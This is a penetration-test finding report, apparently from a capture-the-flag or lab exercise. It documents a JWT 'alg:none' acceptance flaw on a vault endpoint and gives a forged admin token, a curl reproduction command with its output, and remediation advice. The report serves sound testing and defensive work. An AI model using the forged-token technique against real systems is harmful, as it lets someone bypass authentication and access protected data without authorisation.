---
id: FIND-004
title: JWT alg:none acceptance allows admin token forgery on /api/v2/vault/flag
severity: critical
cvss: 9.8
category: jwt-weakness
endpoint: GET /api/v2/vault/flag
verification_status: verified
verification_rationale: "Fresh positive reproduction f004_pos.json returned WSB{jwt-alg-none-admin} with forged alg:none admin JWT; negative control f004_neg.json returned 'admin role required' and f004_user_vault.json 403 for user token. JWT alg:none confirmed."
report_status: draft
---

# FIND-004 — JWT `alg:none` Acceptance (Admin Token Forgery)

## Summary
The v2 API accepts a JWT with `"alg":"none"` and no signature. A forged token
claiming `role:admin` is trusted and returns the vault flag.

## Proof string
Forged token:
`eyJhbGciOiAibm9uZSIsICJ0eXAiOiAiSldUIn0.eyJzdWIiOiAiYWRtaW4iLCAidWlkIjogMSwgInJvbGUiOiAiYWRtaW4ifQ.`

`GET /api/v2/vault/flag` with `Authorization: Bearer <forged>` →
**`{"flag":"WSB{jwt-alg-none-admin}","ok":true,"user":"admin"}`**

## Reproduction
```
TOKEN='eyJhbGciOiAibm9uZSIsICJ0eXAiOiAiSldUIn0.eyJzdWIiOiAiYWRtaW4iLCAidWlkIjogMSwgInJvbGUiOiAiYWRtaW4ifQ.'
curl -s -H "Authorization: Bearer $TOKEN" \
  http://host.docker.internal:5001/api/v2/vault/flag
# → {"flag":"WSB{jwt-alg-none-admin}","ok":true,"user":"admin"}
```

## Evidence
- `findings/evidence/04_jwt_alg_none_vault.json`

## Impact
Complete authentication/authorization bypass for the v2 API. Any attacker can
forge an admin token and access protected resources (vault flag, admin audit
key via role claim).

## Remediation
Reject `alg:none`; pin the expected algorithm (HS256/RS256) and verify the
signature against a server-side key. Do not trust the `role` claim without
signature validation.

## Uncertainty
Confirmed by direct observation. The forged token was accepted only for the
v2 JWT-gated endpoints; session-gated `/admin` rejected it (see negative
results).
